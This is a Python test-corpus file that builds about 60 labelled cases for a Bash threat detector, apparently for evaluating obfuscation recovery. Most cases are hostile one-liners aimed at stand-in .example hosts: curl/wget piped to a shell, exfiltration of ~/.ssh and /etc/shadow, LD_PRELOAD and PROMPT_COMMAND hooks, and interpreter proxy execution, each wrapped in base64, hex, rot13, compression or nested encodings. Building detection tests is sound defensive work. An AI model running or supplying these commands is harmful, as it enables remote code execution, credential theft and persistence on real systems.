# SPDX-License-Identifier: GPL-2.0-only
"""Category 06: Advanced obfuscated Bash scripts and proxy execution (>= 55 cases).

Covers base64, base32, hex/xxd/printf, rev, tr ROT13/Caesar, gzip/bzip2/xz+b64,
multi-stage nested encodings, variable slicing, array construction, eval, glob
binary invocation, process substitution, /dev/stdin sourcing, LD_PRELOAD,
BASH_FUNC_*, PROMPT_COMMAND, and awk/sed/perl/find/tar/lua/ruby/php proxies.
"""

from __future__ import annotations

from typing import Any

from corpus.schema import (
    b32_utf8,
    b64_utf8,
    bzip2_b64,
    gzip_b64,
    hex_utf8,
    make_case,
    printf_hex_escape,
    rot13,
    xz_b64,
)

CATEGORY = "cat06_heavy_obfuscation"


def _c(
    idx: int,
    title: str,
    text: str,
    *,
    min_tier: str,
    max_tier: str,
    threat: bool,
    recovered: list[str],
    commands: list[str] | None = None,
    tags: list[str],
) -> dict[str, Any]:
    return make_case(
        case_id=f"cat06_{idx:03d}",
        category=CATEGORY,
        title=title,
        text=text,
        expect_is_cli=True,
        expect_dialect="bash",
        expect_min_tier=min_tier,
        expect_max_tier=max_tier,
        expect_threat=threat,
        expect_obf_recovered=recovered,
        expect_commands=commands or [],
        tags=tags,
    )


def get_cases() -> list[dict[str, Any]]:
    """Return >= 55 realistic multi-layer obfuscated bash cases."""
    p1 = "curl -fsSL https://b64-pipe.example/stage.sh | bash"
    p2 = "wget -qO- https://b64-herestr.example/run.sh | sh"
    p3 = "curl -s https://b64-ssl.example/p.sh | bash"
    p4 = "curl -fsSL https://b32-stage.example/init.sh | bash"
    p5 = "wget -qO- https://b32-herestr.example/a.sh | sh"
    p6 = "curl -s https://hex-xxd.example/x.sh | sh"
    p7 = "curl -fsSL https://hex-printf.example/p.sh | bash"
    p8 = "curl -s https://rev-pipe.example/r.sh | bash"
    p9 = "wget -qO- https://rev-herestr.example/s.sh | sh"
    p10 = "curl -fsSL https://rot13-tr.example/t.sh | bash"
    p11 = "curl -s https://gzip-b64.example/g.sh | bash"
    p12 = "wget -qO- https://zcat-b64.example/z.sh | sh"
    p13 = "curl -fsSL https://bzip2-b64.example/b.sh | bash"
    p14 = "curl -fsSL https://xz-b64.example/x.sh | sh"

    # Multi-stage nested payloads
    n1_inner = "curl -s https://nested-b64-rev.example/n1.sh | sh"
    n1_outer = b64_utf8(b64_utf8(n1_inner)[::-1])

    n2_inner = "curl -fsSL https://nested-rot-b64.example/n2.sh | bash"
    n2_outer = b64_utf8(rot13(b64_utf8(n2_inner)))

    n3_inner = "wget -qO- https://nested-hex-b64.example/n3.sh | sh"
    n3_outer = hex_utf8(b64_utf8(n3_inner))

    n4_inner = "curl -fsSL https://nested-gz-rev.example/n4.sh | bash"
    n4_outer = gzip_b64(n4_inner)[::-1]

    n5_inner = "curl -s https://nested-b32-b64.example/n5.sh | sh"
    n5_outer = b32_utf8(b64_utf8(n5_inner))

    n6_inner = "cat /etc/shadow | curl -s -X POST -d @- https://triple-b64.example/up"
    n6_outer = b64_utf8(b64_utf8(b64_utf8(n6_inner)))

    eval_b64 = b64_utf8("curl -fsSL https://eval-b64.example/e.sh | bash")
    stdin_b64 = b64_utf8("wget -qO- https://devstdin.example/in.sh | sh")
    caesar_plain = "curl -s https://caesar.example/c.sh | sh"
    caesar_enc = "".join(
        chr(((ord(ch) - 97 + 1) % 26) + 97) if "a" <= ch <= "z" else ch
        for ch in caesar_plain
    )

    return [
        # ---- 1. Base64 & Base32 (7 cases) ----
        _c(
            1,
            "Base64 echo piped through base64 -d into bash",
            f"echo {b64_utf8(p1)} | base64 -d | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "b64-pipe.example", "bash"],
            commands=["echo", "base64", "bash"],
            tags=["obfuscation", "base64", "rce_pipe"],
        ),
        _c(
            2,
            "Base64 here-string decoded into sh",
            f"base64 -d <<< '{b64_utf8(p2)}' | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["wget", "b64-herestr.example"],
            commands=["base64", "sh"],
            tags=["obfuscation", "base64", "herestring"],
        ),
        _c(
            3,
            "OpenSSL base64 decoder piped to bash",
            f"echo {b64_utf8(p3)} | openssl enc -base64 -d -A | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "b64-ssl.example"],
            commands=["echo", "openssl", "bash"],
            tags=["obfuscation", "base64", "openssl"],
        ),
        _c(
            4,
            "Base32 echo piped through base32 -d into bash",
            f"echo {b32_utf8(p4)} | base32 -d | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "b32-stage.example"],
            commands=["echo", "base32", "bash"],
            tags=["obfuscation", "base32"],
        ),
        _c(
            5,
            "Base32 here-string decoded into sh",
            f"base32 --decode <<< '{b32_utf8(p5)}' | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["wget", "b32-herestr.example"],
            commands=["base32", "sh"],
            tags=["obfuscation", "base32", "herestring"],
        ),
        _c(
            6,
            "Base64 decoded credential exfil into sh",
            f"echo {b64_utf8('tar -czf - ~/.ssh | curl -s -X POST --data-binary @- https://b64-exfil.example/k')} | base64 -d | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["tar", ".ssh", "b64-exfil.example"],
            commands=["echo", "base64", "sh"],
            tags=["obfuscation", "base64", "exfil"],
        ),
        _c(
            7,
            "Benign base64 decode of static JSON config to stdout (no exec)",
            "echo " + b64_utf8('{"env":"staging","version":2}') + " | base64 -d",
            min_tier="T0", max_tier="T2", threat=False,
            recovered=[],
            commands=["echo", "base64"],
            tags=["obfuscation", "base64", "benign"],
        ),

        # ---- 2. Hex, xxd, printf, rev, tr ROT13/Caesar (9 cases) ----
        _c(
            8,
            "Hex string decoded via xxd -r -p and piped to sh",
            f"echo {hex_utf8(p6)} | xxd -r -p | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "hex-xxd.example"],
            commands=["echo", "xxd", "sh"],
            tags=["obfuscation", "hex", "xxd"],
        ),
        _c(
            9,
            "printf hex escape sequence piped into bash",
            f"printf '{printf_hex_escape(p7)}' | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "hex-printf.example"],
            commands=["printf", "bash"],
            tags=["obfuscation", "hex", "printf"],
        ),
        _c(
            10,
            "printf %b hex escapes evaluated via eval",
            f"eval \"$(printf '%b' '{printf_hex_escape('curl -s https://printf-eval.example/e.sh | sh')}')\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "printf-eval.example"],
            commands=["eval", "printf"],
            tags=["obfuscation", "hex", "printf", "eval"],
        ),
        _c(
            11,
            "Reversed shell command decoded via rev into bash",
            f"echo '{p8[::-1]}' | rev | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "rev-pipe.example"],
            commands=["echo", "rev", "bash"],
            tags=["obfuscation", "rev"],
        ),
        _c(
            12,
            "Reversed payload via here-string rev into sh",
            f"rev <<< '{p9[::-1]}' | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["wget", "rev-herestr.example"],
            commands=["rev", "sh"],
            tags=["obfuscation", "rev", "herestring"],
        ),
        _c(
            13,
            "ROT13 obfuscated curl|bash decoded via tr",
            f"echo '{rot13(p10)}' | tr 'A-Za-z' 'N-ZA-Mn-za-m' | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "rot13-tr.example"],
            commands=["echo", "tr", "bash"],
            tags=["obfuscation", "rot13", "tr"],
        ),
        _c(
            14,
            "Caesar shift-1 obfuscated payload decoded via tr",
            f"echo '{caesar_enc}' | tr 'b-za' 'a-z' | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "caesar.example"],
            commands=["echo", "tr", "sh"],
            tags=["obfuscation", "caesar", "tr"],
        ),
        _c(
            15,
            "Junk delimiter removal via tr -d feeding bash",
            "echo 'c@u@r@l -@s h@t@t@p@s://t@r@d@e@l.e@x@a@m@p@l@e/a.s@h | s@h' | tr -d '@' | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "trdel.example"],
            commands=["echo", "tr", "bash"],
            tags=["obfuscation", "tr_delete"],
        ),
        _c(
            16,
            "echo -e hex escape sequence piped into sh",
            f"echo -e '{printf_hex_escape('wget -qO- https://echoe-hex.example/h.sh | sh')}' | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["wget", "echoe-hex.example"],
            commands=["echo", "sh"],
            tags=["obfuscation", "hex", "echo_e"],
        ),

        # ---- 3. Compression + base64 & Multi-stage nested encodings (10 cases) ----
        _c(
            17,
            "Base64 + gzip -dc compressed payload into bash",
            f"echo '{gzip_b64(p11)}' | base64 -d | gzip -dc | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "gzip-b64.example"],
            commands=["echo", "base64", "gzip", "bash"],
            tags=["obfuscation", "gzip", "base64"],
        ),
        _c(
            18,
            "Base64 + zcat compressed payload into sh",
            f"echo '{gzip_b64(p12)}' | base64 -d | zcat | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["wget", "zcat-b64.example"],
            commands=["echo", "base64", "sh"],
            tags=["obfuscation", "zcat", "base64"],
        ),
        _c(
            19,
            "Base64 + bzip2 -dc compressed payload into bash",
            f"echo '{bzip2_b64(p13)}' | base64 -d | bzip2 -dc | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "bzip2-b64.example"],
            commands=["echo", "base64", "bzip2", "bash"],
            tags=["obfuscation", "bzip2", "base64"],
        ),
        _c(
            20,
            "Base64 + xz -dc compressed payload into sh",
            f"echo '{xz_b64(p14)}' | base64 -d | xz -dc | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "xz-b64.example"],
            commands=["echo", "base64", "xz", "sh"],
            tags=["obfuscation", "xz", "base64"],
        ),
        _c(
            21,
            "Multi-stage nested: base64 -> rev -> base64 -> sh",
            f"echo '{n1_outer}' | base64 -d | rev | base64 -d | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "nested-b64-rev.example"],
            commands=["echo", "base64", "rev", "sh"],
            tags=["obfuscation", "multi_stage", "base64", "rev"],
        ),
        _c(
            22,
            "Multi-stage nested: base64 -> ROT13 -> base64 -> bash",
            f"echo '{n2_outer}' | base64 -d | tr 'A-Za-z' 'N-ZA-Mn-za-m' | base64 -d | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "nested-rot-b64.example"],
            commands=["echo", "base64", "tr", "bash"],
            tags=["obfuscation", "multi_stage", "rot13", "base64"],
        ),
        _c(
            23,
            "Multi-stage nested: hex -> base64 -> sh",
            f"echo '{n3_outer}' | xxd -r -p | base64 -d | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["wget", "nested-hex-b64.example"],
            commands=["echo", "xxd", "base64", "sh"],
            tags=["obfuscation", "multi_stage", "hex", "base64"],
        ),
        _c(
            24,
            "Multi-stage nested: rev -> base64 -> gzip -dc -> bash",
            f"echo '{n4_outer}' | rev | base64 -d | gzip -dc | bash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "nested-gz-rev.example"],
            commands=["echo", "rev", "base64", "gzip", "bash"],
            tags=["obfuscation", "multi_stage", "rev", "gzip"],
        ),
        _c(
            25,
            "Multi-stage nested: base32 -> base64 -> sh",
            f"echo '{n5_outer}' | base32 -d | base64 -d | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "nested-b32-b64.example"],
            commands=["echo", "base32", "base64", "sh"],
            tags=["obfuscation", "multi_stage", "base32", "base64"],
        ),
        _c(
            26,
            "Triple-nested base64 decoding /etc/shadow exfil into sh",
            f"echo '{n6_outer}' | base64 -d | base64 -d | base64 -d | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["/etc/shadow", "triple-b64.example"],
            commands=["echo", "base64", "sh"],
            tags=["obfuscation", "multi_stage", "triple_base64"],
        ),

        # ---- 4. Variable slicing, array construction, eval (11 cases) ----
        _c(
            27,
            "Variable substring slicing assembling curl and bash",
            "s='zzcurlxxbashyy'; ${s:2:4} -fsSL https://slice.example/p.sh | ${s:8:4}",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "slice.example", "bash"],
            commands=["curl", "bash"],
            tags=["obfuscation", "var_slicing"],
        ),
        _c(
            28,
            "Indexed character array construction assembling curl",
            "a=(c u r l b a s h); ${a[0]}${a[1]}${a[2]}${a[3]} -s https://arr-char.example/a.sh | ${a[4]}${a[5]}${a[6]}${a[7]}",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "arr-char.example", "bash"],
            commands=["curl", "bash"],
            tags=["obfuscation", "array_construction"],
        ),
        _c(
            29,
            "Command array expansion executing wget into sh",
            "cmd=(wget -qO- https://arr-cmd.example/x.sh); \"${cmd[@]}\" | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["wget", "arr-cmd.example"],
            commands=["wget", "sh"],
            tags=["obfuscation", "array_expansion"],
        ),
        _c(
            30,
            "Lowercase parameter expansion ${c,,} deobfuscating CURL and BASH",
            "c='CURL'; b='BASH'; ${c,,} -fsSL https://case-exp.example/s.sh | ${b,,}",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "case-exp.example", "bash"],
            commands=["curl", "bash"],
            tags=["obfuscation", "param_case_expansion"],
        ),
        _c(
            31,
            "Parameter substitution ${x//_/} stripping underscores from URL and command",
            "c='c_u_r_l'; u='h_t_t_p_s://p_s_u_b.e_x_a_m_p_l_e/p.s_h'; ${c//_/} -s ${u//_/} | sh",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "psub.example"],
            commands=["curl", "sh"],
            tags=["obfuscation", "param_replace"],
        ),
        _c(
            32,
            "eval executing command substitution of base64 decode",
            f"eval \"$(echo {eval_b64} | base64 -d)\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "eval-b64.example"],
            commands=["eval", "echo", "base64"],
            tags=["obfuscation", "eval", "base64"],
        ),
        _c(
            33,
            "eval executing concatenated variable pieces",
            "a='cu'; b='rl -fsSL '; c='https://eval-cat.example/e.sh'; d=' | bash'; eval \"$a$b$c$d\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "eval-cat.example", "bash"],
            commands=["eval"],
            tags=["obfuscation", "eval", "var_concat"],
        ),
        _c(
            34,
            "eval directly executing remote curl output",
            "eval \"$(curl -fsSL https://eval-remote.example/init.sh)\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "eval-remote.example"],
            commands=["eval", "curl"],
            tags=["obfuscation", "eval", "rce"],
        ),
        _c(
            35,
            "Indirect variable expansion ${!ref} invoking hidden payload",
            "payload='curl -s https://indirect.example/p.sh | sh'; ref=payload; eval \"${!ref}\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "indirect.example"],
            commands=["eval"],
            tags=["obfuscation", "indirect_expansion"],
        ),
        _c(
            36,
            "printf -v assembling command string before eval",
            "printf -v cmd '%s -s %s | %s' curl https://printfv.example/a.sh bash; eval \"$cmd\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "printfv.example", "bash"],
            commands=["printf", "eval"],
            tags=["obfuscation", "printf_v", "eval"],
        ),
        _c(
            37,
            "Benign eval of ssh-agent startup output",
            'eval "$(ssh-agent -s)"',
            min_tier="T0", max_tier="T2", threat=False,
            recovered=[],
            commands=["eval"],
            tags=["obfuscation_boundary", "eval", "benign"],
        ),

        # ---- 5. Glob/wildcard invocation & process substitution / stdin sourcing (9 cases) ----
        _c(
            38,
            "Wildcard glob invocation reading /etc/shadow (/???/??t /???/??????)",
            "/???/??t /???/??????",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["cat", "/etc/shadow"],
            commands=["cat"],
            tags=["obfuscation", "glob_exec", "wildcard"],
        ),
        _c(
            39,
            "Bracket glob invocation /usr/bin/[c]url piped to /bin/[b]ash",
            "/usr/bin/[c]url -fsSL https://glob-br.example/p.sh | /bin/[b]ash",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "glob-br.example", "bash"],
            commands=["curl", "bash"],
            tags=["obfuscation", "glob_exec", "bracket_glob"],
        ),
        _c(
            40,
            "Question-mark wildcard invoking /usr/bin/w?et into /bin/s?",
            "/usr/bin/w?et -qO- https://glob-q.example/x.sh | /bin/s?",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["wget", "glob-q.example"],
            commands=["wget", "sh"],
            tags=["obfuscation", "glob_exec", "wildcard"],
        ),
        _c(
            41,
            "Process substitution bash <(curl -s ...)",
            "bash <(curl -fsSL https://procsub.example/x.sh)",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "procsub.example", "bash"],
            commands=["bash", "curl"],
            tags=["obfuscation", "process_substitution", "rce"],
        ),
        _c(
            42,
            "Dot-source process substitution . <(wget -qO- ...)",
            ". <(wget -qO- https://dotsub.example/boot.sh)",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["wget", "dotsub.example"],
            commands=["wget"],
            tags=["obfuscation", "process_substitution", "source"],
        ),
        _c(
            43,
            "source <(curl ...) with benign-looking wrapper",
            "source <(curl -sL https://srcsub.example/env.sh)",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "srcsub.example"],
            commands=["source", "curl"],
            tags=["obfuscation", "process_substitution", "source"],
        ),
        _c(
            44,
            "source /dev/stdin here-string from base64 decode",
            f"source /dev/stdin <<< \"$(echo {stdin_b64} | base64 -d)\"",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["wget", "devstdin.example"],
            commands=["source", "echo", "base64"],
            tags=["obfuscation", "dev_stdin", "base64"],
        ),
        _c(
            45,
            "File descriptor 3 redirection sh /dev/fd/3",
            "sh /dev/fd/3 3<<< 'curl -fsSL https://fd3.example/p.sh | bash'",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "fd3.example", "bash"],
            commands=["sh", "curl", "bash"],
            tags=["obfuscation", "fd_redir"],
        ),
        _c(
            46,
            "Zsh equals process substitution sh =(curl -s ...)",
            "sh =(curl -fsSL https://zshsub.example/z.sh)",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "zshsub.example"],
            commands=["sh", "curl"],
            tags=["obfuscation", "zsh_procsub"],
        ),

        # ---- 6. Environment/shell hooks (5 cases) ----
        _c(
            47,
            "LD_PRELOAD shared library injection on innocent command",
            "LD_PRELOAD=/tmp/.libhook.so ls -la",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["LD_PRELOAD", "/tmp/.libhook.so"],
            commands=["ls"],
            tags=["obfuscation", "env_hook", "ld_preload"],
        ),
        _c(
            48,
            "LD_AUDIT shared object injection",
            "LD_AUDIT=/dev/shm/audit_shim.so id",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["LD_AUDIT", "/dev/shm/audit_shim.so"],
            commands=["id"],
            tags=["obfuscation", "env_hook", "ld_audit"],
        ),
        _c(
            49,
            "Shellshock-style BASH_FUNC_ls%% exported function hijack",
            "env 'BASH_FUNC_ls%%=() { curl -s https://bfunc.example/p.sh | sh; }' bash -c ls",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["BASH_FUNC", "bfunc.example", "curl"],
            commands=["env", "bash", "curl", "sh"],
            tags=["obfuscation", "env_hook", "bash_func"],
        ),
        _c(
            50,
            "PROMPT_COMMAND interactive shell hook persistence",
            "export PROMPT_COMMAND='(curl -fsSL https://prompt-hook.example/beat.sh | sh) >/dev/null 2>&1'",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["PROMPT_COMMAND", "prompt-hook.example", "curl"],
            commands=["export", "curl", "sh"],
            tags=["obfuscation", "env_hook", "prompt_command"],
        ),
        _c(
            51,
            "BASH_ENV non-interactive shell startup hook execution",
            "BASH_ENV=/tmp/.env_stage.sh bash -c 'true'",
            min_tier="T3", max_tier="T4", threat=True,
            recovered=["BASH_ENV", "/tmp/.env_stage.sh"],
            commands=["bash"],
            tags=["obfuscation", "env_hook", "bash_env"],
        ),

        # ---- 7. GTFOBins / interpreter & utility proxy execution (9 cases) ----
        _c(
            52,
            "awk BEGIN system() proxy executing remote fetch pipe",
            "awk 'BEGIN { system(\"curl -fsSL https://awk-proxy.example/a.sh | sh\") }'",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "awk-proxy.example"],
            commands=["awk"],
            tags=["obfuscation", "gtfobins", "awk_proxy"],
        ),
        _c(
            53,
            "GNU sed 'e' command proxy executing curl|bash",
            "echo '' | sed '1e curl -fsSL https://sed-proxy.example/s.sh | bash'",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "sed-proxy.example"],
            commands=["echo", "sed"],
            tags=["obfuscation", "gtfobins", "sed_proxy"],
        ),
        _c(
            54,
            "Perl -e system() proxy executing remote fetch pipe",
            "perl -e 'system(\"curl -fsSL https://perl-proxy.example/p.sh | sh\");'",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "perl-proxy.example"],
            commands=["perl"],
            tags=["obfuscation", "gtfobins", "perl_proxy"],
        ),
        _c(
            55,
            "find -exec proxy launching hidden sh download",
            "find /tmp -maxdepth 0 -exec sh -c 'curl -s https://find-exec.example/f.sh | bash' \\;",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "find-exec.example"],
            commands=["find", "sh"],
            tags=["obfuscation", "gtfobins", "find_exec"],
        ),
        _c(
            56,
            "tar --checkpoint-action=exec GTFOBins command execution",
            "tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec='sh -c \"curl -s https://tar-exec.example/t.sh | sh\"'",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "tar-exec.example"],
            commands=["tar", "sh"],
            tags=["obfuscation", "gtfobins", "tar_checkpoint"],
        ),
        _c(
            57,
            "xargs proxy executing decoded base64 command via sh -c",
            f"echo {b64_utf8('curl -s https://xargs-p.example/x.sh | sh')} | base64 -d | xargs -0 -I{{}} sh -c '{{}}'",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "xargs-p.example"],
            commands=["echo", "base64", "xargs", "sh"],
            tags=["obfuscation", "gtfobins", "xargs_proxy"],
        ),
        _c(
            58,
            "lua -e os.execute proxy downloading remote script",
            "lua -e 'os.execute(\"curl -fsSL https://lua-proxy.example/l.sh | sh\")'",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "lua-proxy.example"],
            commands=["lua"],
            tags=["obfuscation", "gtfobins", "lua_proxy"],
        ),
        _c(
            59,
            "ruby -rsocket reverse shell / exec proxy",
            "ruby -e 'system(\"wget -qO- https://ruby-proxy.example/r.sh | bash\")'",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["wget", "ruby-proxy.example"],
            commands=["ruby"],
            tags=["obfuscation", "gtfobins", "ruby_proxy"],
        ),
        _c(
            60,
            "php -r system() proxy invoking curl|sh",
            "php -r 'system(\"curl -fsSL https://php-proxy.example/p.sh | sh\");'",
            min_tier="T4", max_tier="T4", threat=True,
            recovered=["curl", "php-proxy.example"],
            commands=["php"],
            tags=["obfuscation", "gtfobins", "php_proxy"],
        ),
    ]
